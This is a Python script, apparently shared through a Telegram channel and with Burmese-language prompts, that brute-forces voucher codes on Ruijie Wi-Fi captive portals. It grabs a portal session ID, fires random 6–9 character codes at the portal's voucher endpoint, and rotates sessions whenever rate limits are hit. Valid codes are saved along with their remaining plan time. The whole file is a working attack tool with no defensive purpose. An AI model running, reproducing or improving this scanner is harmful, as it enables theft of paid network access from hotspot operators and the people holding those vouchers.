#!/usr/bin/env python3
# ═══════════════════════════════════════════════════════════════
# 🚀 RUIJIE VOUCHER CODE SCANNER
# ➡️ TELEGRAM - @code_scanner4
# ═══════════════════════════════════════════════════════════════
import os, sys, time, random, json, string, sqlite3, re, html, collections
import asyncio, aiohttp, requests, urllib3
from urllib.parse import urlparse, parse_qs, urljoin
from rich.console import Console
from rich.layout import Layout
from rich.panel import Panel
from rich.live import Live
from rich.table import Table
from rich.align import Align
from rich.text import Text
from rich.prompt import Prompt, Confirm
from rich.box import ROUNDED

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ===== CONFIG =====
DB_FILE = "scanner_data.db"
STATE_FILE = "scanner_state.json"
HITS_FILE = "hits.txt"
DEBUG_FILE = "debug.log"

TIMEOUT = 5
SESSION_LIMIT = 18
CONCURRENCY_LIMIT = 10
TARGET_SPEED = 6           # 6/sec = 360/min = 720 per 2 min
DEBUG_EVERY = 50

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
]

console = Console()
requests_session = requests.Session()
requests_session.headers.update({"User-Agent": random.choice(USER_AGENTS)})

stats = {
    "tested": 0,
    "hits": [],
    "status": "Waiting...",
    "current_code": "----",
    "session_uses": 0,
    "wrong": 0,
    "limit": 0,
    "expired": 0,
    "net_error": 0,
    "hit": 0,
}
stop_event = None

_speed_q = collections.deque(maxlen=500)
_aio_session = None
_debug_counter = 0


def record_check():
    _speed_q.append(time.time())


def calc_speed():
    now = time.time()
    return sum(1 for t in _speed_q if now - t <= 1.0)


def clear_screen():
    try:
        os.system("cls" if os.name == "nt" else "clear")
    except Exception:
        pass


def format_time(seconds):
    try:
        seconds = int(seconds)
        h = seconds // 3600
        m = (seconds % 3600) // 60
        s = seconds % 60
        return f"{h:02d}:{m:02d}:{s:02d}"
    except Exception:
        return "00:00:00"


def normalize_hits(hits):
    if not hits:
        return []
    out = []
    for h in hits:
        if isinstance(h, dict):
            out.append({
                "code": h.get("code", ""),
                "plan": h.get("plan", "Active"),
                "time": h.get("time", "--:--:--"),
            })
        elif isinstance(h, str):
            out.append({"code": h, "plan": "Active", "time": "--:--:--"})
    return out


def hits_codes_only(hits):
    return [h.get("code") if isinstance(h, dict) else h for h in hits]


def init_db():
    try:
        conn = sqlite3.connect(DB_FILE, timeout=10, check_same_thread=False)
        conn.execute("CREATE TABLE IF NOT EXISTS tried_codes (code TEXT PRIMARY KEY)")
        conn.commit()
        return conn
    except Exception:
        return None


def is_tried(conn, code):
    if conn is None:
        return False
    try:
        return conn.execute(
            "SELECT 1 FROM tried_codes WHERE code=?", (code,)
        ).fetchone() is not None
    except Exception:
        return False


def mark_tried(conn, code):
    if conn is None:
        return
    try:
        conn.execute("INSERT OR IGNORE INTO tried_codes (code) VALUES (?)", (code,))
        conn.commit()
    except Exception:
        pass


def load_state():
    try:
        with open(STATE_FILE) as f:
            return json.load(f)
    except Exception:
        return None


def save_state(mode, tested, hits, prefix=None):
    try:
        with open(STATE_FILE, "w") as f:
            json.dump({
                "mode": mode, "tested": tested, "hits": hits, "prefix": prefix
            }, f)
    except Exception:
        pass


def clear_state():
    try:
        os.remove(STATE_FILE)
    except Exception:
        pass


def extract_session(value):
    if not value:
        return None
    try:
        value = html.unescape(value)
    except Exception:
        pass
    try:
        q = parse_qs(urlparse(value).query)
        for k, v in q.items():
            if k.lower() == "sessionid" and v:
                return v[0]
    except Exception:
        pass
    try:
        m = re.search(r"sessionId=([a-zA-Z0-9_-]+)", value, re.IGNORECASE)
        return m.group(1) if m else None
    except Exception:
        return None


def fetch_session():
    probes = [
        "http://connectivitycheck.gstatic.com/generate_204",
        "http://captive.apple.com/hotspot-detect.html",
    ]
    for url in probes:
        try:
            r = requests_session.get(url, timeout=8, allow_redirects=True, verify=False)
        except Exception:
            continue
        try:
            p = urlparse(r.url)
            if "gstatic.com" in p.netloc or "apple.com" in p.netloc:
                continue
            portal_base = f"{p.scheme}://{p.netloc}"
            cands = [r.url, r.text]
            cands.extend(h.headers.get("Location", "") for h in r.history)
            cands.extend(h.url for h in r.history)
            for c in cands:
                sid = extract_session(c)
                if sid:
                    return portal_base, sid
            try:
                m = re.search(
                    r"(?:self|window)\.location\.href\s*=\s*['\"]([^'\"]+)['\"]",
                    r.text,
                )
                if m:
                    nxt = urljoin(r.url, m.group(1))
                    r2 = requests_session.get(nxt, timeout=8, allow_redirects=True, verify=False)
                    sid = extract_session(r2.url) or extract_session(r2.text)
                    if sid:
                        return portal_base, sid
            except Exception:
                pass
        except Exception:
            continue
    return None, None


def _deep_search_hit(data, depth=0, _context=None):
    if depth > 20 or not isinstance(data, dict):
        return None
    if _context is None:
        _context = {
            "logon_url": "", "profile": "", "total_min": 0,
            "auth_result": None, "welcome": "", "success": None,
        }
    URL_KEYS = {
        "logonurl", "loginurl", "redirecturl", "url", "targeturl",
        "location", "href", "logon", "login", "nexturl", "authurl",
    }
    PROFILE_KEYS = {
        "profilename", "profile", "username", "user", "name",
        "plan", "account", "accountname",
    }
    MIN_KEYS = {
        "totalminutes", "minutes", "balance", "time", "duration",
        "remainingminutes", "remainminutes",
    }
    AUTH_KEYS = {"authresult", "authres", "resultcode", "result"}
    SUCCESS_KEYS = {"success", "ok", "valid", "auth"}

    for key, val in data.items():
        if not isinstance(key, str):
            continue
        kl = key.lower().replace(" ", "").replace("_", "").replace("-", "")
        if kl in {k.replace("_", "") for k in AUTH_KEYS}:
            if _context["auth_result"] is None:
                _context["auth_result"] = val
            continue
        if kl in {k.replace("_", "") for k in SUCCESS_KEYS}:
            if _context["success"] is None and isinstance(val, (bool, int)):
                _context["success"] = val
            continue
        if kl in {k.replace("_", "") for k in URL_KEYS}:
            if isinstance(val, str) and val.strip() and not _context["logon_url"]:
                _context["logon_url"] = val.strip()
            continue
        if kl in {k.replace("_", "") for k in PROFILE_KEYS}:
            if isinstance(val, (str, int)) and val:
                s = str(val).strip()
                if s and not s.startswith(("http", "/")) and not _context["profile"]:
                    _context["profile"] = s
            continue
        if kl in {k.replace("_", "") for k in MIN_KEYS}:
            try:
                v = int(val or 0)
                if v > _context["total_min"]:
                    _context["total_min"] = v
            except (ValueError, TypeError):
                pass
            continue

    for val in data.values():
        if isinstance(val, dict):
            _deep_search_hit(val, depth + 1, _context)
        elif isinstance(val, list):
            for item in val:
                if isinstance(item, dict):
                    _deep_search_hit(item, depth + 1, _context)

    if depth != 0:
        return None

    is_hit = False
    ar = _context["auth_result"]
    if ar is not None and str(ar).strip().lower() in ("1", "true", "yes", "success", "ok"):
        is_hit = True
    if _context["success"] in (True, 1):
        is_hit = True
    lu = _context["logon_url"]
    if lu and len(lu) > 20 and "sessionid" in lu.lower() and ("http" in lu.lower() or "/webauth" in lu.lower()):
        is_hit = True
    if _context["profile"] and _context["total_min"] > 0:
        is_hit = True
    return {"is_hit": True, **_context} if is_hit else None


def classify_response(data, raw_text=""):
    if data is None:
        return ("error", None)
    if isinstance(data, str):
        t = data.lower()
        if not t.strip():
            return ("error", None)
        if re.search(r'sessionId[=:"\']+([A-Za-z0-9_-]{6,})', data, re.I):
            return ("hit", {"is_hit": True})
        if any(x in t for x in ("limit", "exceed", "too many", "frequency")):
            return ("limit", None)
        if any(x in t for x in ("expired", "out of date")):
            return ("expired", None)
        try:
            start = data.find("{")
            end = data.rfind("}") + 1
            if start >= 0 and end > start:
                data = json.loads(data[start:end])
        except Exception:
            return ("wrong", None)
    if not isinstance(data, dict):
        return ("wrong", None)
    if not data:
        return ("error", None)

    hit_info = _deep_search_hit(data, 0, None)
    if hit_info and hit_info["is_hit"]:
        return ("hit", hit_info)

    ar_val = None

    def find_ar(d):
        nonlocal ar_val
        if not isinstance(d, dict):
            return
        for k, v in d.items():
            if isinstance(k, str) and k.lower().replace("_", "") in ("authresult", "authres", "resultcode"):
                if ar_val is None:
                    ar_val = v
                    return
            if isinstance(v, dict):
                find_ar(v)

    find_ar(data)
    if ar_val is not None:
        a = str(ar_val).strip().lower()
        if a == "2":
            return ("expired", None)
        if a == "-1":
            return ("error", None)
        return ("wrong", None)

    success = data.get("success")
    if success is False or success == 0:
        return ("wrong", None)
    if success is True or success == 1:
        return ("expired", None)

    msgs = [str(data.get(k)).lower() for k in ("message", "msg", "error", "info") if data.get(k)]
    all_msg = " ".join(msgs)
    if any(x in all_msg for x in ("limit", "exceed", "too many", "frequency")):
        return ("limit", None)
    if any(x in all_msg for x in ("expired", "out of date")):
        return ("expired", None)
    return ("wrong", None)


def _balance_dicts(value):
    if isinstance(value, dict):
        yield value
        for child in value.values():
            yield from _balance_dicts(child)
    elif isinstance(value, list):
        for child in value:
            yield from _balance_dicts(child)


def _format_plan_name(value):
    try:
        minutes = int(float(value))
    except Exception:
        return "Unknown"
    if minutes <= 0:
        return "Expired"
    hours = minutes // 60
    days = hours // 24
    if days > 0:
        return f"{days} Day" if days == 1 else f"{days} Days"
    if hours > 0:
        return f"{hours} Hr" if hours == 1 else f"{hours} Hrs"
    return f"{minutes} Min"


async def fetch_voucher_plan(portal_base, code, session_id):
    urls = [
        f"{portal_base}/api/auth/balance/getBalance/{code}",
        f"{portal_base}/api/auth/balance/getBalance/{session_id}",
    ]
    headers = {
        "accept": "application/json",
        "content-type": "application/json;",
        "user-agent": random.choice(USER_AGENTS),
        "x-requested-with": "XMLHttpRequest",
        "Origin": portal_base,
        "Referer": f"{portal_base}/download/static/maccauth/src/balance.html?sessionId={session_id}",
    }
    for url in urls:
        try:
            sess = await get_aio_session()
            async with sess.get(
                url,
                headers=headers,
                params={"sessionId": session_id, "accessCode": code},
                ssl=False,
            ) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    for res in _balance_dicts(data):
                        plan_name = (
                            res.get("profileName")
                            or res.get("planName")
                            or res.get("packageName")
                            or res.get("productName")
                            or res.get("profile")
                        )
                        if plan_name and plan_name != "Unknown":
                            return str(plan_name)
                        for key in (
                            "remainingMinutes", "remainMinutes", "leftMinutes",
                            "remainingTimeMinutes", "durationMinutes",
                            "totalMinutes", "totalTime",
                        ):
                            if res.get(key) is not None:
                                t = _format_plan_name(res[key])
                                if t:
                                    return f"☃️ {t}"
        except Exception:
            pass
    return "☃️ Verified"


async def get_aio_session():
    global _aio_session
    if _aio_session is None or _aio_session.closed:
        connector = aiohttp.TCPConnector(limit=50, force_close=False)
        _aio_session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=TIMEOUT),
        )
    return _aio_session


async def async_test_code(portal_base, session_id, code):
    global _debug_counter
    url = f"{portal_base}/api/auth/voucher/?lang=en_US"
    headers = {
        "Content-Type": "application/json",
        "Origin": portal_base,
        "User-Agent": random.choice(USER_AGENTS),
    }
    payload = {
        "accessCode": code,
        "sessionId": session_id,
        "apiVersion": 1,
        "authCode": "ABCD",
    }
    try:
        sess = await get_aio_session()
        async with sess.post(url, json=payload, headers=headers, ssl=False) as resp:
            try:
                data = await resp.json()
            except Exception:
                data = await resp.text()

            _debug_counter += 1
            if _debug_counter % DEBUG_EVERY == 0:
                try:
                    with open(DEBUG_FILE, "a", encoding="utf-8") as f:
                        f.write(
                            f"[{time.strftime('%H:%M:%S')}] #{_debug_counter} "
                            f"{code} -> HTTP {resp.status}: {str(data)[:200]}\n"
                        )
                except Exception:
                    pass

            return resp.status, data
    except Exception:
        return 0, None


def gen_code(mode, length, prefix=None):
    prefix = str(prefix) if prefix else ""
    rem = max(0, length - len(prefix))
    if rem == 0:
        return prefix[:length]
    if mode == "num":
        suffix = "".join(random.choices(string.digits, k=rem))
    elif mode == "eng":
        suffix = "".join(random.choices(string.ascii_lowercase, k=rem))
    elif mode == "mix":
        suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=rem))
    else:
        suffix = "".join(random.choices(string.digits, k=rem))
    return prefix + suffix


def make_layout(mode_name, current_code, tested, elapsed, status, hits,
                running_logs, session_uses, prefix_disp):
    layout = Layout()
    layout.split_column(
        Layout(name="header", size=5),
        Layout(name="live", size=11),
        Layout(name="console_logs", ratio=1),
        Layout(name="hits", ratio=1),
    )

    header_text = Text()
    header_text.append("🚀 RUIJIE VOUCHER CODE SCANNER 🚀\n", style="bold bright_magenta")
    header_text.append("➡️ TELEGRAM - @code_scanner4", style="bold bright_cyan")
    layout["header"].update(
        Panel(Align.center(header_text), border_style="bright_magenta", box=ROUNDED)
    )

    s_disp = "Waiting for SID..." if status != "Active" else "Active"
    s_color = "bold bright_magenta" if status != "Active" else "bold bright_green"

    speed = calc_speed()
    live_text = Text()
    live_text.append(
        f"SPEED: {speed:>3}/s  |  CHECKED: {tested:<6}  |  POOL: {session_uses}\n",
        style="bold bright_cyan",
    )
    live_text.append(
        f"RUNNING: {elapsed}\n",
        style="bold bright_yellow",
    )
    live_text.append(
        f"WRONG: {stats['wrong']}  |  LIMIT: {stats['limit']}  |  "
        f"EXPIRED: {stats['expired']}  |  NETERR: {stats['net_error']}  |  HIT: {stats['hit']}\n",
        style="bold bright_red",
    )
    live_text.append("─" * 58 + "\n", style="bright_cyan")
    live_text.append("CURRENT: ", style="white")
    live_text.append(f"{current_code}\n", style="bold bright_green")
    live_text.append("MODE: ", style="white")
    live_text.append(f"{mode_name}", style="bold bright_yellow")
    live_text.append("  |  PREFIX: ", style="white")
    live_text.append(f"{prefix_disp}\n", style="bold bright_yellow")
    live_text.append("STATUS : ", style="white")
    live_text.append(s_disp, style=s_color)

    layout["live"].update(Panel(live_text, border_style="bright_cyan", box=ROUNDED))

    log_table = Table(show_header=False, expand=True, box=None, padding=0)
    log_table.add_column("Logs")
    for lg in running_logs[-4:]:
        log_table.add_row(f"[white]{lg}[/white]")
    if not running_logs:
        log_table.add_row("[dim]System ready. Waiting for execution...[/dim]")
    layout["console_logs"].update(
        Panel(log_table, title="[ LOGS ]", border_style="bright_blue", box=ROUNDED)
    )

    hits_table = Table(show_header=True, header_style="bold bright_magenta", expand=True, box=ROUNDED)
    hits_table.add_column("No.", width=5, justify="center")
    hits_table.add_column("Valid Code", justify="center")
    hits_table.add_column("Plan / Balance", justify="center")
    hits_table.add_column("Time", width=10, justify="center")
    for i, h in enumerate(hits[-10:], 1):
        if isinstance(h, dict):
            c, p, t = h.get("code", ""), h.get("plan", "Active"), h.get("time", "--:--:--")
        else:
            c, p, t = h, "Active", "--:--:--"
        hits_table.add_row(
            str(i),
            f"[bold green]{c}[/bold green]",
            f"[yellow]{p}[/yellow]",
            f"[dim cyan]{t}[/dim cyan]",
        )
    if not hits:
        hits_table.add_row("", "[dim]No hits yet...[/dim]", "", "")
    layout["hits"].update(
        Panel(hits_table, title=f"🎯 Hits ({len(hits)})", border_style="bright_green", box=ROUNDED)
    )
    return layout


async def async_scan_loop(mode, length, prefix=None, start_tested=0, start_hits=None):
    global stop_event
    stop_event = asyncio.Event()
    mode_name = f"{mode.upper()} {length}"
    prefix_disp = prefix if prefix else "Random"
    stats["tested"] = start_tested
    stats["hits"] = normalize_hits(start_hits) if start_hits else []
    for k in ("wrong", "limit", "expired", "net_error", "hit"):
        stats[k] = 0

    conn = init_db()
    running_logs = []
    start_time = time.time()
    net_error_streak = 0
    last_status = ""

    sem = asyncio.Semaphore(CONCURRENCY_LIMIT)
    session_ref = {"sid": None, "base": None, "uses": 0}
    pending_tasks = set()

    initial = make_layout(
        mode_name, "----", stats["tested"], "00:00:00", "Waiting",
        stats["hits"], running_logs, session_ref["uses"], prefix_disp
    )
    live = Live(initial, refresh_per_second=4, screen=False)
    live.start()

    def push_log(msg):
        nonlocal last_status
        if msg != last_status:
            running_logs.clear()
            running_logs.append(f"[dim]{time.strftime('%H:%M:%S')}[/dim] {msg}")
            last_status = msg

    async def fire_one(code):
        nonlocal net_error_streak
        async with sem:
            if not session_ref["sid"]:
                return
            stats["current_code"] = code
            stats["tested"] += 1
            stats["status"] = "Active"
            record_check()

            status_code, data = await async_test_code(
                session_ref["base"], session_ref["sid"], code
            )
            if status_code == 0:
                stats["net_error"] += 1
                net_error_streak += 1
                return
            net_error_streak = 0

            classification, hit_info = classify_response(data)
            if classification == "hit":
                stats["hit"] += 1
                existing = hits_codes_only(stats["hits"])
                if code not in existing:
                    now = time.strftime("%H:%M:%S")
                    plan_desc = await fetch_voucher_plan(
                        session_ref["base"], code, session_ref["sid"]
                    )
                    stats["hits"].append({"code": code, "plan": plan_desc, "time": now})
                    try:
                        with open(HITS_FILE, "a", encoding="utf-8") as f:
                            f.write(f"[{now}] CODE: {code} | PLAN: {plan_desc}\n")
                    except Exception:
                        pass
                    push_log(f"[bold bright_green]🎉 FOUND: {code}[/bold bright_green]")
            elif classification == "limit":
                stats["limit"] += 1
                push_log("[red]🚫 Rate Limit မိသည်။ Session အသစ်ယူမည်။[/red]")
                session_ref["sid"] = None
                await asyncio.sleep(15)
            elif classification == "expired":
                stats["expired"] += 1
                push_log("[yellow]⏰ Session သက်တမ်းကုန်သည်။[/yellow]")
                session_ref["sid"] = None
            else:
                stats["wrong"] += 1

    async def session_manager():
        while not stop_event.is_set():
            if not session_ref["sid"]:
                stats["status"] = "Waiting"
                push_log("[yellow]🔍 Session ရှာနေသည်...[/yellow]")
                base, sid = await asyncio.to_thread(fetch_session)
                if not sid:
                    push_log("[red]❌ Session မရပါ။ ၅ စက္ကန့်နေပြီး ပြန်ရှာမည်။[/red]")
                    await asyncio.sleep(5)
                    continue
                session_ref["base"] = base
                session_ref["sid"] = sid
                session_ref["uses"] = 0
                net_error_streak = 0
                push_log("[green]✅ Session ရပါပြီ။ စတင်ရှာမည်။[/green]")
            else:
                session_ref["uses"] += 1
                if session_ref["uses"] >= SESSION_LIMIT:
                    push_log("[cyan]🔄 Session limit ပြည့်သည်။ အသစ်လဲမည်။[/cyan]")
                    session_ref["sid"] = None
            await asyncio.sleep(1)

    manager_task = asyncio.create_task(session_manager())
    interval = 1.0 / TARGET_SPEED

    try:
        next_send = time.time()
        ui_tick = time.time()
        while not stop_event.is_set():
            if not session_ref["sid"]:
                await asyncio.sleep(0.1)
                continue

            code = gen_code(mode, length, prefix=prefix)
            if is_tried(conn, code):
                continue
            mark_tried(conn, code)

            t = asyncio.create_task(fire_one(code))
            pending_tasks.add(t)
            t.add_done_callback(pending_tasks.discard)

            if len(pending_tasks) > CONCURRENCY_LIMIT * 3:
                await asyncio.wait(
                    pending_tasks, timeout=0.01, return_when=asyncio.FIRST_COMPLETED
                )

            next_send += interval
            now = time.time()
            if next_send > now:
                await asyncio.sleep(next_send - now)
            else:
                next_send = now

            if now - ui_tick >= 0.25:
                live.update(make_layout(
                    mode_name, stats["current_code"], stats["tested"],
                    format_time(time.time() - start_time), stats["status"],
                    stats["hits"], running_logs, session_ref["uses"], prefix_disp
                ))
                ui_tick = now

    except KeyboardInterrupt:
        pass
    finally:
        manager_task.cancel()
        for t in pending_tasks:
            t.cancel()
        live.stop()
        save_state(mode_name, stats["tested"], stats["hits"], prefix)
        if _aio_session and not _aio_session.closed:
            await _aio_session.close()


def show_banner():
    clear_screen()
    console.print(Panel(
        Align.center(Text(
            "🚀 RUIJIE VOUCHER CODE SCANNER 🚀\n"
            "➡️ TELEGRAM - @code_scanner4",
            style="bold bright_magenta"
        )),
        border_style="bright_magenta", box=ROUNDED
    ))
    console.print()


def ask_mode():
    while True:
        show_banner()
        try:
            menu = Text("\n  [1] 🔢 NUM\n  [2] 🔤 ENG\n  [3] 🔀 MIX\n  [0] 🚪 BACK\n", style="bold cyan")
            console.print(Panel(menu, title="[bold magenta]Mode ရွေးပါ[/]", border_style="bright_cyan", box=ROUNDED))
            choice = Prompt.ask("[bold cyan]➜ ရွေးချယ်ပါ[/bold cyan]").strip()
        except KeyboardInterrupt:
            raise
        except Exception:
            return None
        if choice == "0":
            return None
        if choice not in ("1", "2", "3"):
            continue
        return {"1": "num", "2": "eng", "3": "mix"}[choice]


def ask_length(mode):
    while True:
        clear_screen()
        try:
            menu = Text("\n  [6] 6 Characters\n  [7] 7 Characters\n  [8] 8 Characters\n  [9] 9 Characters\n  [0] BACK\n", style="bold cyan")
            console.print(Panel(menu, title="[bold]အရှည် ရွေးပါ[/]", border_style="bright_cyan", box=ROUNDED))
            length = Prompt.ask("[bold cyan]➜ အရှည်[/bold cyan]").strip()
        except KeyboardInterrupt:
            raise
        except Exception:
            return None
        if length == "0":
            return None
        if length not in ("6", "7", "8", "9"):
            continue
        return int(length)


def ask_prefix():
    show_banner()
    try:
        menu = Text(
            "\n  ထိပ်စီး (Prefix) ထည့်ပါ\n"
            "  ဥပမာ - 2 (သို့) 2026\n"
            "  ဗလာထားရင် လုံးဝ Random\n\n",
            style="bold cyan",
        )
        console.print(Panel(menu, title="[bold]ထိပ်စီး (Prefix)[/]", border_style="bright_cyan", box=ROUNDED))
        p = Prompt.ask("[bold cyan]➜ Prefix[/bold cyan]").strip()
        return p if p else None
    except KeyboardInterrupt:
        raise
    except Exception:
        return None


def run():
    while True:
        state = load_state()
        if state:
            try:
                m, l = state["mode"].split("_")
                tested = state.get("tested", 0)
                hits = normalize_hits(state.get("hits", []))
                saved_prefix = state.get("prefix")

                clear_screen()
                console.print(Panel(
                    Align.center(Text("💾  ရှာလက်စ အခြေအနေ တွေ့ပါတယ်", style="bold yellow")),
                    border_style="yellow", box=ROUNDED
                ))
                info = Text()
                info.append("  🎯 Mode    : ", style="cyan")
                info.append(f"{m.upper()} {l}\n", style="bold white")
                if saved_prefix:
                    info.append("  🔝 Prefix  : ", style="cyan")
                    info.append(f"{saved_prefix}\n", style="bold yellow")
                info.append("  📊 Tested  : ", style="cyan")
                info.append(f"{tested:,}\n", style="bold white")
                info.append("  🎁 Hits    : ", style="cyan")
                info.append(f"{len(hits)}\n", style="bold green")
                console.print(Panel(info, title="လက်ရှိ အခြေအနေ", border_style="green", box=ROUNDED))

                if Confirm.ask("[bold yellow]➜ ဒီအတိုင်း ဆက်ရှာမလား? (Y/n)[/bold yellow]", default=True):
                    asyncio.run(async_scan_loop(
                        m, int(l), saved_prefix,
                        start_tested=tested, start_hits=hits
                    ))
                    return
                else:
                    clear_state()
                    console.print("[yellow]🔄 အစကနေ ပြန်စတော့မည်။[/yellow]")
                    time.sleep(1)
                    continue
            except KeyboardInterrupt:
                raise
            except Exception:
                clear_state()

        mode = ask_mode()
        if mode is None:
            return
        length = ask_length(mode)
        if length is None:
            continue
        prefix = ask_prefix()
        clear_state()
        asyncio.run(async_scan_loop(mode, length, prefix))
        return


def main():
    run()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        console.print("\n[bold yellow]🚪 Interrupted[/]")
        sys.exit(0)
    except Exception as e:
        console.print(f"[bold red]❌ Fatal: {e}[/]")
        import traceback
        traceback.print_exc()